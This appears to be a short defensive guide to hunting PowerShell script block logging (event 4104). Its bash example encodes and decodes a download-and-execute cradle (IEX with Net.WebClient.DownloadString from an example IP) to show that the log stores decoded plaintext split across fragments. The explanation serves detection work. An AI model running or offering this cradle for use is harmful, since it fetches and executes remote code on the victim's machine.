**4104 records the script block after PowerShell parsed and decoded it, so an `-EncodedCommand` argument is stored as readable text and the decode is a formality that proves which event you are looking at.**

```bash
enc=$(printf '%s' 'IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.7/a.ps1")' | iconv -f UTF-8 -t UTF-16LE | base64 -w0)
echo "argument on the command line: -EncodedCommand $enc"
python3 -c "
import base64,sys
e=sys.argv[1]
text=base64.b64decode(e).decode('utf-16-le')
print('decoded script block:', text)
print('4104 fragment: ScriptBlockId=<guid> MessageNumber=1 MessageTotal=1')
" "$enc"
```

The decode prints `decoded script block: IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.7/a.ps1")` — the same text a 4104 event stores in its message body, which is why you hunt in the log rather than in the process-creation record. A long script is split across events sharing one `ScriptBlockId` and ordered by `MessageNumber` with `MessageTotal` giving the count, so join the fragments before judging the content.
Failure looks like searching 4104 for the base64 string and finding nothing (the log holds plaintext, not the argument), or treating one fragment as the whole script — a single `MessageNumber=3` of `MessageTotal=7` shows only part of the payload.
